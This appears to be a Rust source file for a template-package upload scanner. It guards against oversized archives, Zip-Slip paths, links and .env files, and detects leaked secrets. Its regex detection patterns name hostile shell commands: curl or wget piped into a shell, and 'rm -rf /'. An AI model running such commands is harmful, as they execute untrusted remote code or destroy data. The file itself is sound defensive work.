//! `.tplpkg` security & secret scanner: size guard, secret signature detection, Zip-Slip/symlink/.env rejection, structural spec verification, and suspicious command flagging.

use std::collections::BTreeSet;
use std::io::Read;
use std::path::{Component, Path};
use std::sync::LazyLock;

use chrono::Utc;
use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::CloudError;

pub const MAX_TPLPKG_BYTES: usize = wpmmcc_protocol::MAX_TPLPKG_ARCHIVE_BYTES;
const MAX_UNCOMPRESSED_BYTES: u64 = 100 * 1024 * 1024;
const MAX_ENTRIES: usize = 10_000;
/// Per-entry text-scan / evidence buffer cap (PUB-02 streaming bound).
const MAX_ENTRY_BUFFER_BYTES: usize = 8 * 1024 * 1024;
/// Chunk size for per-entry streaming secret/suspicious scans.
const ENTRY_SCAN_CHUNK_BYTES: usize = 64 * 1024;
/// Overlap retained across chunks so multi-byte / regex matches are not split-missed.
const ENTRY_SCAN_OVERLAP_BYTES: usize = 1024;
/// Zstd decoder max window log (`2^23` = 8 MiB) — bounds decompression working set.
const ZSTD_WINDOW_LOG_MAX: u32 = 23;
const ZSTD_MAGIC: [u8; 4] = [0x28, 0xB5, 0x2F, 0xFD];

const REQUIRED_CORE_FILES: &[&str] = &[
    "template.json",
    "scaffold/workspace.toml",
    "scaffold/AGENTS.md",
    "scaffold/standards/constitution.md",
];

static RE_SECRET_SK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"sk-[A-Za-z0-9_-]{12,}").expect("valid regex"));
static RE_SECRET_GHP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"ghp_[A-Za-z0-9]{12,}").expect("valid regex"));
static RE_SECRET_AKIA: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"AKIA[0-9A-Z]{16}").expect("valid regex"));
static RE_SECRET_PRIVKEY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").expect("valid regex")
});

static RE_SUSPICIOUS_CURL_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bcurl\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_WGET_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bwget\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_RM_RF_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*r[a-z]*f[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});
static RE_SUSPICIOUS_RM_FR_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*f[a-z]*r[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub is_zstd_archive: bool,
    pub entry_count: usize,
    pub total_uncompressed_bytes: u64,
    pub flagged_for_review: bool,
    pub warnings: Vec<String>,
    pub scanned_at: String,
    pub spec_compliant: bool,
    pub detected_profile: Option<String>,
    pub has_wizard_schema: bool,
    pub missing_required_files: Vec<String>,
    /// Floating OCI tags (`:latest`, `*-latest`, untagged, …). Paid/official publish Fail-Closed.
    #[serde(default)]
    pub floating_image_refs: Vec<String>,
    #[serde(skip)]
    pub(crate) evidence: ArchiveEvidence,
}

#[derive(Debug, Clone, Default)]
pub(crate) struct ArchiveEvidence {
    pub(crate) template_id: Option<String>,
    pub(crate) version: Option<String>,
    pub(crate) content_blake3: Option<String>,
    pub(crate) services: Option<Vec<ArchiveService>>,
}

#[derive(Debug, Clone)]
pub(crate) struct ArchiveService {
    pub(crate) id: String,
    pub(crate) optional: bool,
    pub(crate) compose: bool,
}

/// Validate that a template `profile` matches one of the 6 canonical domain slugs.
pub fn validate_profile_slug(profile: &str) -> Result<(), CloudError> {
    match profile.trim() {
        "web" | "script" | "ai-llm" | "monorepo" | "app" | "hardware" => Ok(()),
        other => Err(CloudError::BadRequest(format!(
            "无效的模板画像 profile `{other}`（仅支持 web / script / ai-llm / monorepo / app / hardware）"
        ))),
    }
}

/// Inspect raw `.tplpkg` bytes before storage & publication without strict structural spec enforcement.
pub fn scan_tplpkg_bytes(bytes: &[u8]) -> Result<ScanReport, CloudError> {
    scan_tplpkg_bytes_with_spec(bytes, None, false)
}

/// Inspect raw `.tplpkg` bytes for secrets, traversal, suspicious scripts, and optional structural spec compliance.
pub fn scan_tplpkg_bytes_with_spec(
    bytes: &[u8],
    expected_profile: Option<&str>,
    strict_spec: bool,
) -> Result<ScanReport, CloudError> {
    check_tplpkg_size(bytes.len())?;

    let mut warnings = Vec::new();
    let mut floating_image_refs = Vec::new();
    // PUB-02: do **not** `from_utf8_lossy` the whole compressed archive — scan per entry only.

    let is_zstd_archive = bytes.starts_with(&ZSTD_MAGIC);
    if strict_spec && !is_zstd_archive {
        return Err(CloudError::BadRequest(
            "严格发布模式下必须上传有效的 ZSTD (.tplpkg) 归档包".to_string(),
        ));
    }
    let mut entry_count = 0usize;
    let mut total_uncompressed_bytes = bytes.len() as u64;
    // Collision keys for all entries (files + dirs).
    let mut seen_collision_keys = BTreeSet::new();
    // Collision keys for file entries only (required-core / wizard presence).
    let mut archived_files = BTreeSet::new();
    let mut template_json_bytes: Option<Vec<u8>> = None;
    let mut wpmmcc_json_bytes: Option<Vec<u8>> = None;
    let mut workspace_toml_bytes: Option<Vec<u8>> = None;
    let mut run_json_bytes: Option<Vec<u8>> = None;
    let mut wizard_schema_bytes: Option<Vec<u8>> = None;

    if is_zstd_archive {
        let mut decoder = zstd::stream::read::Decoder::new(std::io::Cursor::new(bytes))
            .map_err(|e| CloudError::BadRequest(format!("模板 ZSTD 解压失败: {e}")))?;
        decoder
            .window_log_max(ZSTD_WINDOW_LOG_MAX)
            .map_err(|e| CloudError::BadRequest(format!("模板 ZSTD window_log_max 设置失败: {e}")))?;
        let mut limited = decoder.take(MAX_UNCOMPRESSED_BYTES + 1);
        let mut archive = tar::Archive::new(&mut limited);
        let entries = archive
            .entries()
            .map_err(|e| CloudError::BadRequest(format!("模板 TAR 归档解析失败: {e}")))?;

        let mut scanned_uncompressed = 0u64;
        let mut entry_buf = Vec::new();
        let mut scan_chunk = vec![0u8; ENTRY_SCAN_CHUNK_BYTES];

        for entry_res in entries {
            let mut entry = entry_res
                .map_err(|e| CloudError::BadRequest(format!("模板归档条目损坏: {e}")))?;
            entry_count = entry_count.saturating_add(1);
            if entry_count > MAX_ENTRIES {
                return Err(CloudError::BadRequest(format!(
                    "模板归档文件数量超出上限 ({MAX_ENTRIES})"
                )));
            }

            let raw_path_bytes = entry.path_bytes();
            let raw_path = String::from_utf8_lossy(&raw_path_bytes).to_string();

            let entry_type = entry.header().entry_type();
            if entry_type.is_symlink() || entry_type.is_hard_link() {
                return Err(CloudError::BadRequest(format!(
                    "模板包禁止包含符号链接或硬链接: {raw_path}"
                )));
            }

            validate_safe_archive_path(&raw_path)?;
            // H04: shared normalize rejects `\`, `:`, reserved names — no silent `\` → `/`.
            let norm_path = normalize_archive_path(&raw_path)?;
            // PUB-01 / IMP-04: same excluded-name rules as pm-engine (`.git` fold, agent configs).
            validate_excluded_archive_path(&norm_path, &raw_path)?;
            let collision = wpmmcc_protocol::archive_path::collision_key(
                &wpmmcc_protocol::archive_path::NormPath {
                    posix: norm_path.clone(),
                },
            );
            // H04: collision_key duplicates are fatal for files *and* directory entries.
            if !seen_collision_keys.insert(collision.clone()) {
                return Err(CloudError::BadRequest(format!(
                    "模板包不允许重复归档路径: {norm_path}"
                )));
            }

            if entry_type.is_dir() {
                continue;
            }

            archived_files.insert(collision);
            validate_allowed_filename(&norm_path, &raw_path)?;

            let declared_size = entry.header().size().unwrap_or(0);
            if scanned_uncompressed.saturating_add(declared_size) > MAX_UNCOMPRESSED_BYTES {
                return Err(CloudError::BadRequest(
                    "模板解压后总体积超过 100MB 安全上限".to_string(),
                ));
            }

            let remaining_budget = MAX_UNCOMPRESSED_BYTES.saturating_sub(scanned_uncompressed);
            let entry_cap = (remaining_budget as usize)
                .min(MAX_ENTRY_BUFFER_BYTES)
                .saturating_add(1);
            entry_buf.clear();
            read_entry_streaming_scan(
                &mut entry,
                entry_cap,
                &raw_path,
                &mut entry_buf,
                &mut scan_chunk,
                &mut warnings,
                &mut floating_image_refs,
            )?;

            scanned_uncompressed = scanned_uncompressed.saturating_add(entry_buf.len() as u64);
            if scanned_uncompressed > MAX_UNCOMPRESSED_BYTES {
                return Err(CloudError::BadRequest(
                    "模板解压后总体积超过 100MB 安全上限".to_string(),
                ));
            }
            if entry_buf.len() > MAX_ENTRY_BUFFER_BYTES {
                return Err(CloudError::BadRequest(format!(
                    "模板归档单文件超出流式扫描缓冲上限 ({MAX_ENTRY_BUFFER_BYTES} bytes): {raw_path}"
                )));
            }

            match norm_path.as_str() {
                "template.json" => template_json_bytes = Some(entry_buf.clone()),
                "scaffold/wpmmcc.json" => wpmmcc_json_bytes = Some(entry_buf.clone()),
                "scaffold/workspace.toml" => workspace_toml_bytes = Some(entry_buf.clone()),
                "scaffold/run.json" => run_json_bytes = Some(entry_buf.clone()),
                "wizard.schema.json" => wizard_schema_bytes = Some(entry_buf.clone()),
                _ => {}
            }
        }
        total_uncompressed_bytes = scanned_uncompressed;
    }

    let missing_required_files: Vec<String> = if is_zstd_archive {
        REQUIRED_CORE_FILES
            .iter()
            .filter(|req| {
                // archived_files holds collision_key (ASCII-folded); lookup must match.
                let key = wpmmcc_protocol::archive_path::collision_key(
                    &wpmmcc_protocol::archive_path::NormPath {
                        posix: (*req).to_string(),
                    },
                );
                !archived_files.contains(&key)
            })
            .map(|s| (*s).to_string())
            .collect()
    } else {
        Vec::new()
    };

    let has_wizard_schema = archived_files.contains(&wpmmcc_protocol::archive_path::collision_key(
        &wpmmcc_protocol::archive_path::NormPath {
            posix: "wizard.schema.json".to_string(),
        },
    ));
    let mut evidence = ArchiveEvidence::default();
    let mut template_json_err: Option<String> = None;
    let detected_profile: Option<String> = if let Some(ref tj_bytes) = template_json_bytes {
        match serde_json::from_slice::<serde_json::Value>(tj_bytes) {
            Ok(val) => {
                if !val.is_object() {
                    template_json_err = Some("根值必须为 JSON 对象".to_string());
                    None
                } else {
                    let string_field = |key| val.get(key).and_then(|v| v.as_str()).map(str::to_owned);
                    evidence.template_id = string_field("template_id");
                    evidence.version = string_field("version");
                    evidence.content_blake3 = string_field("content_blake3");
                    val.get("profile")
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(ToString::to_string)
                }
            }
            Err(e) => {
                template_json_err = Some(e.to_string());
                None
            }
        }
    } else {
        None
    };

    let mut recipe_errors = Vec::new();
    if is_zstd_archive {
        if let Some(ref bytes) = wpmmcc_json_bytes {
            validate_wpmmcc_json(bytes, &mut recipe_errors);
        }
        if let Some(ref bytes) = workspace_toml_bytes {
            validate_workspace_toml(bytes, &mut recipe_errors);
            if strict_spec {
                evidence.services = std::str::from_utf8(bytes)
                    .ok()
                    .and_then(|raw| wpmmcc_recipe_parser::parse_and_validate_workspace_recipe(raw).ok())
                    .map(|recipe| {
                        recipe
                            .services
                            .into_iter()
                            .map(|svc| ArchiveService {
                                id: svc.id,
                                optional: svc.optional,
                                compose: wpmmcc_recipe_parser::is_compose_provider(&svc.provider),
                            })
                            .collect()
                    });
            }
        }
        if let Some(ref bytes) = run_json_bytes {
            validate_run_json(bytes, &mut recipe_errors);
        }
        if let Some(ref bytes) = wizard_schema_bytes {
            validate_wizard_schema_json(bytes, &mut recipe_errors);
        }
    }

    let profile_valid = detected_profile
        .as_deref()
        .is_some_and(|p| validate_profile_slug(p).is_ok());
    let spec_compliant = is_zstd_archive
        && missing_required_files.is_empty()
        && template_json_err.is_none()
        && profile_valid
        && recipe_errors.is_empty();

    if strict_spec {
        if !missing_required_files.is_empty() {
            return Err(CloudError::BadRequest(format!(
                "模板包不符合 .tplpkg 结构规范，缺少必需文件: {}",
                missing_required_files.join(", ")
            )));
        }
        if let Some(err) = template_json_err {
            return Err(CloudError::BadRequest(format!(
                "template.json 不是合法的 JSON: {err}"
            )));
        }
        let Some(ref detected) = detected_profile else {
            return Err(CloudError::BadRequest(
                "template.json 缺少有效的字符串字段 `profile`".to_string(),
            ));
        };
        validate_profile_slug(detected)?;
        if let Some(exp) = expected_profile {
            let clean_exp = exp.trim();
            if detected.as_str() != clean_exp {
                return Err(CloudError::BadRequest(format!(
                    "template.json 中的 profile (`{detected}`) 与目标 profile (`{clean_exp}`) 不一致"
                )));
            }
        }
        if !recipe_errors.is_empty() {
            return Err(CloudError::BadRequest(format!(
                "模板包配方校验失败: {}",
                recipe_errors.join("; ")
            )));
        }
    }

    Ok(ScanReport {
        is_zstd_archive,
        entry_count,
        total_uncompressed_bytes,
        flagged_for_review: !warnings.is_empty(),
        warnings,
        scanned_at: Utc::now().to_rfc3339(),
        spec_compliant,
        detected_profile,
        has_wizard_schema,
        missing_required_files,
        floating_image_refs,
        evidence,
    })
}

pub(crate) fn check_tplpkg_size(bytes: usize) -> Result<(), CloudError> {
    if bytes > MAX_TPLPKG_BYTES {
        return Err(CloudError::TemplateUploadTooLarge);
    }
    if bytes == 0 {
        return Err(CloudError::BadRequest("模板包不能为空".to_string()));
    }
    Ok(())
}

fn validate_wpmmcc_json(bytes: &[u8], errors: &mut Vec<String>) {
    match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(val) => {
            let Some(obj) = val.as_object() else {
                errors.push("scaffold/wpmmcc.json 必须为 JSON 对象".to_string());
                return;
            };
            if let Some(sv) = obj.get("schema_version")
                && sv.as_str() != Some("1.0")
            {
                errors.push(format!(
                    "scaffold/wpmmcc.json 的 schema_version 必须为 \"1.0\"（收到: {sv}）"
                ));
            }
        }
        Err(e) => errors.push(format!("scaffold/wpmmcc.json 不是合法的 JSON: {e}")),
    }
}

fn validate_workspace_toml(bytes: &[u8], errors: &mut Vec<String>) {
    let Ok(toml_str) = std::str::from_utf8(bytes) else {
        errors.push("scaffold/workspace.toml 必须为有效 UTF-8 文本".to_string());
        return;
    };
    errors.extend(wpmmcc_recipe_parser::collect_workspace_toml_scan_errors(toml_str));
}

fn validate_run_json(bytes: &[u8], errors: &mut Vec<String>) {
    match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(val) => {
            let Some(obj) = val.as_object() else {
                errors.push("scaffold/run.json 必须为 JSON 对象".to_string());
                return;
            };
            if let Some(sv) = obj.get("schema_version")
                && sv.as_str() != Some("1.0")
            {
                errors.push(format!(
                    "scaffold/run.json 的 schema_version 必须为 \"1.0\"（收到: {sv}）"
                ));
            }
            if !obj.get("targets").is_some_and(|v| v.is_array()) {
                errors.push("scaffold/run.json 缺少有效的数组字段 `targets`".to_string());
            }
        }
        Err(e) => errors.push(format!("scaffold/run.json 不是合法的 JSON: {e}")),
    }
}

const ALLOWED_WIZARD_FIELD_TYPES: &[&str] = &["string", "integer", "number", "boolean", "select"];

fn validate_wizard_field_object(
    label: &str,
    fobj: &serde_json::Map<String, serde_json::Value>,
    errors: &mut Vec<String>,
) {
    if let Some(type_val) = fobj.get("field_type").or_else(|| fobj.get("type")) {
        match type_val.as_str().map(str::trim) {
            Some(ty) if ALLOWED_WIZARD_FIELD_TYPES.contains(&ty) => {}
            Some(unsupported) => errors.push(format!(
                "wizard.schema.json 字段 `{label}` 的类型 `{unsupported}` 不受支持（仅支持 string / integer / number / boolean / select）"
            )),
            None => errors.push(format!(
                "wizard.schema.json 字段 `{label}` 的 type 必须为受支持的字符串类型（string / integer / number / boolean / select）"
            )),
        }
    }
    if let Some(def_val) = fobj.get("default_value").or_else(|| fobj.get("default"))
        && !def_val.is_null()
        && !(def_val.is_string() || def_val.is_number() || def_val.is_boolean())
    {
        errors.push(format!(
            "wizard.schema.json 字段 `{label}` 的 default 必须为标量值（string / number / boolean），不支持数组或对象"
        ));
    }
}

fn validate_wizard_field_array(arr: &[serde_json::Value], errors: &mut Vec<String>) {
    for (idx, item) in arr.iter().enumerate() {
        let Some(fobj) = item.as_object() else {
            errors.push(format!("wizard.schema.json fields[{idx}] 必须为 JSON 对象"));
            continue;
        };
        let label = fobj
            .get("key")
            .or_else(|| fobj.get("name"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string)
            .unwrap_or_else(|| format!("fields[{idx}]"));
        validate_wizard_field_object(&label, fobj, errors);
    }
}

fn validate_wizard_schema_json(bytes: &[u8], errors: &mut Vec<String>) {
    let val = match serde_json::from_slice::<serde_json::Value>(bytes) {
        Ok(v) => v,
        Err(e) => {
            errors.push(format!("wizard.schema.json 不是合法的 JSON: {e}"));
            return;
        }
    };
    let Some(obj) = val.as_object() else {
        errors.push("wizard.schema.json 必须为 JSON 对象".to_string());
        return;
    };

    if let Some(fields_val) = obj.get("fields") {
        if let Some(arr) = fields_val.as_array() {
            validate_wizard_field_array(arr, errors);
        } else {
            errors.push("wizard.schema.json 的 `fields` 必须为数组".to_string());
        }
    }

    if let Some(steps_val) = obj.get("steps") {
        if let Some(steps_arr) = steps_val.as_array() {
            for (s_idx, step) in steps_arr.iter().enumerate() {
                let Some(sobj) = step.as_object() else {
                    errors.push(format!("wizard.schema.json steps[{s_idx}] 必须为 JSON 对象"));
                    continue;
                };
                if let Some(s_fields) = sobj.get("fields") {
                    if let Some(arr) = s_fields.as_array() {
                        validate_wizard_field_array(arr, errors);
                    } else {
                        errors.push(format!(
                            "wizard.schema.json steps[{s_idx}].fields 必须为数组"
                        ));
                    }
                }
            }
        } else {
            errors.push("wizard.schema.json 的 `steps` 必须为数组".to_string());
        }
    }

    if let Some(props_val) = obj.get("properties") {
        if let Some(props) = props_val.as_object() {
            for (key, prop) in props {
                let Some(pobj) = prop.as_object() else {
                    errors.push(format!(
                        "wizard.schema.json properties.{key} 必须为 JSON 对象"
                    ));
                    continue;
                };
                validate_wizard_field_object(key, pobj, errors);
            }
        } else {
            errors.push("wizard.schema.json 的 `properties` 必须为 JSON 对象".to_string());
        }
    }
}

fn normalize_archive_path(raw_path: &str) -> Result<String, CloudError> {
    // Product doc (H04): reject backslash — do not silently convert to `/`.
    let norm = wpmmcc_protocol::archive_path::normalize(raw_path).map_err(|e| {
        CloudError::BadRequest(format!("模板归档路径非法 ({e}): {raw_path}"))
    })?;
    Ok(norm.posix)
}

/// PUB-02: stream an archive entry into a bounded buffer. Secret signatures are
/// checked on overlapping chunk windows (fail-fast); suspicious/floating/compose
/// checks run once on the assembled (capped) entry bytes.
fn read_entry_streaming_scan<R: Read>(
    reader: &mut R,
    max_bytes_plus_one: usize,
    location: &str,
    entry_buf: &mut Vec<u8>,
    chunk: &mut [u8],
    warnings: &mut Vec<String>,
    floating_image_refs: &mut Vec<String>,
) -> Result<(), CloudError> {
    let mut carry = String::new();
    loop {
        let n = reader
            .read(chunk)
            .map_err(|e| CloudError::BadRequest(format!("读取归档条目失败 ({location}): {e}")))?;
        if n == 0 {
            break;
        }
        if entry_buf.len().saturating_add(n) > max_bytes_plus_one {
            // Mirror prior take(budget+1) behaviour: allow one past budget then reject below.
            let room = max_bytes_plus_one.saturating_sub(entry_buf.len());
            entry_buf.extend_from_slice(&chunk[..room.min(n)]);
            break;
        }
        entry_buf.extend_from_slice(&chunk[..n]);

        let chunk_text = String::from_utf8_lossy(&chunk[..n]);
        let combined = if carry.is_empty() {
            chunk_text.into_owned()
        } else {
            let mut s = std::mem::take(&mut carry);
            s.push_str(&chunk_text);
            s
        };
        scan_text_for_secrets(&combined, location)?;
        if combined.len() > ENTRY_SCAN_OVERLAP_BYTES {
            // Overlap must start on a UTF-8 char boundary (CJK/emoji in templates).
            let mut start = combined.len() - ENTRY_SCAN_OVERLAP_BYTES;
            while start > 0 && !combined.is_char_boundary(start) {
                start -= 1;
            }
            carry = combined[start..].to_string();
        } else {
            carry = combined;
        }
    }

    let text = String::from_utf8_lossy(entry_buf);
    collect_suspicious_commands(&text, location, warnings);
    collect_floating_image_refs(&text, location, floating_image_refs);
    // RUN-01 / H03: same compose privilege rules as env-providers `compose up`.
    scan_compose_security(&text, location)?;
    Ok(())
}

fn scan_text_for_secrets(text: &str, location: &str) -> Result<(), CloudError> {
    if RE_SECRET_SK.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 API 私钥 (`sk-*`)"
        )));
    }
    if RE_SECRET_GHP.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 GitHub Token (`ghp_*`)"
        )));
    }
    if RE_SECRET_AKIA.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似云厂商 Access Key (`AKIA*`)"
        )));
    }
    if RE_SECRET_PRIVKEY.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似非对称私钥 PEM 头"
        )));
    }
    Ok(())
}

fn looks_like_compose_archive_path(location: &str) -> bool {
    let lower = location.to_ascii_lowercase();
    if lower.ends_with(".yml") || lower.ends_with(".yaml") {
        return true;
    }
    lower.contains("compose") && lower.ends_with(".json")
}

/// RUN-01: apply shared `validate_compose_security` to archive Compose YAML/JSON.
fn scan_compose_security(text: &str, location: &str) -> Result<(), CloudError> {
    if !looks_like_compose_archive_path(location) {
        return Ok(());
    }
    // Skip obvious non-compose YAML without a services map (cheap pre-filter).
    if !text.contains("services:") && !text.contains("\"services\"") {
        return Ok(());
    }
    let (project_root, compose_dir) = compose_archive_roots(location);
    wpmmcc_recipe_parser::validate_compose_file_text_in_dir(
        text,
        project_root.as_deref(),
        compose_dir.as_deref(),
    )
    .map_err(|e| {
        CloudError::BadRequest(format!("模板 Compose 安全扫描拦截 ({location}): {}", e.0))
    })
}

/// Derive project root + Compose file directory from an archive entry path.
/// Example: `scaffold/deploy/docker-compose.yml` → (`scaffold`, `scaffold/deploy`).
fn compose_archive_roots(location: &str) -> (Option<String>, Option<String>) {
    let norm = location.replace('\\', "/");
    let path = std::path::Path::new(&norm);
    let compose_dir = path.parent().map(|p| {
        let s = p.to_string_lossy();
        if s.is_empty() {
            ".".to_string()
        } else {
            s.into_owned()
        }
    });
    let project_root = compose_dir.as_ref().map(|dir| {
        let p = std::path::Path::new(dir);
        if p.file_name().and_then(|s| s.to_str()) == Some("deploy") {
            match p.parent() {
                Some(parent) => {
                    let s = parent.to_string_lossy();
                    if s.is_empty() {
                        ".".to_string()
                    } else {
                        s.into_owned()
                    }
                }
                None => ".".to_string(),
            }
        } else {
            ".".to_string()
        }
    });
    (project_root, compose_dir)
}

fn collect_floating_image_refs(text: &str, location: &str, out: &mut Vec<String>) {
    let lower_loc = location.to_ascii_lowercase();
    let scan = lower_loc.ends_with(".yml")
        || lower_loc.ends_with(".yaml")
        || lower_loc.ends_with(".toml")
        || lower_loc.contains("compose")
        || lower_loc.ends_with("dockerfile");
    if !scan {
        return;
    }
    for line in text.lines() {
        let trimmed = line.trim();
        let lower = trimmed.to_ascii_lowercase();
        let value = if lower.starts_with("image:") {
            Some(trimmed["image:".len()..].trim())
        } else if lower.starts_with("image =") {
            Some(trimmed["image =".len()..].trim())
        } else if lower.starts_with("from ") {
            Some(
                trimmed["from ".len()..]
                    .split_whitespace()
                    .next()
                    .unwrap_or(""),
            )
        } else {
            None
        };
        let Some(raw) = value else { continue };
        let cleaned = raw
            .trim_matches(|c| c == '"' || c == '\'' || c == ',')
            .trim();
        if cleaned.is_empty() || cleaned.starts_with('$') || cleaned.starts_with('{') {
            continue;
        }
        if is_floating_image_ref(cleaned) {
            let entry = format!("{cleaned} ({location})");
            if !out.iter().any(|e| e == &entry) {
                out.push(entry);
            }
        }
    }
}

fn is_floating_image_ref(image_ref: &str) -> bool {
    if image_ref.contains("@sha256:") {
        return false;
    }
    let name_and_tag = image_ref.rsplit('/').next().unwrap_or(image_ref);
    match name_and_tag.rsplit_once(':') {
        None => true,
        Some((_, tag)) => {
            let tag_l = tag.to_ascii_lowercase();
            matches!(
                tag_l.as_str(),
                "latest" | "main" | "master" | "nightly" | "stable" | "edge" | "dev" | "develop"
            ) || tag_l.ends_with("-latest")
                || tag_l.ends_with("_latest")
        }
    }
}

fn collect_suspicious_commands(text: &str, location: &str, warnings: &mut Vec<String>) {
    if RE_SUSPICIOUS_CURL_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`curl ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_WGET_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`wget ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_RM_RF_ROOT.is_match(text) || RE_SUSPICIOUS_RM_FR_ROOT.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到高危根目录删除命令 (`rm -rf /`)，需人工审核"
        ));
    }
}

fn validate_safe_archive_path(raw_path: &str) -> Result<(), CloudError> {
    if raw_path.is_empty() || raw_path.starts_with('/') || raw_path.starts_with('\\') {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法绝对路径: {raw_path}"
        )));
    }
    if raw_path.contains('\0') {
        return Err(CloudError::BadRequest(
            "模板归档路径包含非法空字符".to_string(),
        ));
    }
    // Check both POSIX and Windows separators regardless of host OS.
    let bytes = raw_path.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法盘符路径: {raw_path}"
        )));
    }
    for seg in raw_path.split(['/', '\\']) {
        if seg == ".." {
            return Err(CloudError::BadRequest(format!(
                "模板归档包含路径穿越 (Zip-Slip): {raw_path}"
            )));
        }
    }
    for comp in Path::new(raw_path).components() {
        match comp {
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(CloudError::BadRequest(format!(
                    "模板归档包含非法路径组件: {raw_path}"
                )));
            }
            Component::Normal(_) | Component::CurDir => {}
        }
    }
    Ok(())
}

/// Keep aligned with `wpmmcc_pm_engine::is_agent_project_config_path` (no pm-engine dep here).
fn is_agent_project_config_path(rel_posix: &str) -> bool {
    let key = wpmmcc_protocol::archive_path::collision_key_of(rel_posix)
        .unwrap_or_else(|_| rel_posix.trim_start_matches("./").to_ascii_lowercase());
    if key.is_empty() {
        return false;
    }
    if key == ".agents/plugins" || key.starts_with(".agents/plugins/") {
        return true;
    }
    const EXACT: &[&str] = &[
        ".mcp.json",
        "opencode.json",
        "opencode.jsonc",
        ".cursor/mcp.json",
        ".vscode/mcp.json",
        ".trae/mcp.json",
        ".codex/config.toml",
        ".factory/mcp.json",
        ".kimi-code/mcp.json",
        ".qoder/settings.json",
        ".cline/mcp.json",
        ".gemini/settings.json",
        ".codeium/windsurf/mcp_config.json",
    ];
    EXACT.iter().any(|p| key == *p)
}

fn is_secret_env_filename(file_name: &str) -> bool {
    let lower = file_name.to_ascii_lowercase();
    if lower == ".env" {
        return true;
    }
    if lower.starts_with(".env.") {
        return !(lower.ends_with(".example")
            || lower.ends_with(".sample")
            || lower.ends_with(".template"));
    }
    false
}

/// Mirror `wpmmcc_pm_engine::is_workspace_excluded` for archive members (PUB-01 / IMP-04).
fn is_workspace_excluded_archive(rel_posix: &str) -> bool {
    let norm = rel_posix.trim_start_matches("./");
    if norm.is_empty() {
        return false;
    }
    if archive_path_is_excluded(norm) {
        return true;
    }
    if let Some(under_scaffold) = norm.strip_prefix("scaffold/") {
        return archive_path_is_excluded(under_scaffold);
    }
    false
}

fn archive_path_is_excluded(norm: &str) -> bool {
    if is_agent_project_config_path(norm) {
        return true;
    }
    let segments: Vec<&str> = norm.split('/').collect();
    for seg in &segments {
        if matches!(
            *seg,
            ".wpmmcc-dev"
                | "node_modules"
                | "target"
                | ".venv"
                | "venv"
                | "releases"
                | ".DS_Store"
        ) {
            return true;
        }
        if seg.eq_ignore_ascii_case(".git") {
            return true;
        }
    }
    let file_name = segments.last().copied().unwrap_or("");
    if matches!(
        file_name,
        "remote-plan.json" | "remote-targets.json" | "remote-plan-deltas"
    ) {
        return true;
    }
    is_secret_env_filename(file_name)
}

fn is_forbidden_container_blob_path(rel_posix: &str) -> bool {
    let norm = rel_posix.trim_start_matches("./");
    if norm == "oci-layout" || norm.ends_with("/oci-layout") {
        return true;
    }
    if norm.starts_with("blobs/sha256/") || norm.contains("/blobs/sha256/") {
        return true;
    }
    let lower = norm.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or("");
    file_name.ends_with(".docker.tar")
        || file_name.ends_with(".oci.tar")
        || file_name == "image.tar"
        || file_name.ends_with("-image.tar")
        || file_name == "docker-save.tar"
}

fn validate_excluded_archive_path(norm_path: &str, raw_path: &str) -> Result<(), CloudError> {
    if is_workspace_excluded_archive(norm_path) {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含禁止路径: {raw_path}"
        )));
    }
    Ok(())
}

fn validate_allowed_filename(norm_path: &str, raw_path: &str) -> Result<(), CloudError> {
    if is_forbidden_container_blob_path(norm_path) {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含容器镜像/OCI 导出物 ({raw_path})"
        )));
    }
    // `.env*` already covered by `is_workspace_excluded_archive`; keep explicit message for secrets.
    let file_name = norm_path.rsplit('/').next().unwrap_or("");
    if is_secret_env_filename(file_name) {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含敏感环境变量文件: {raw_path}"
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
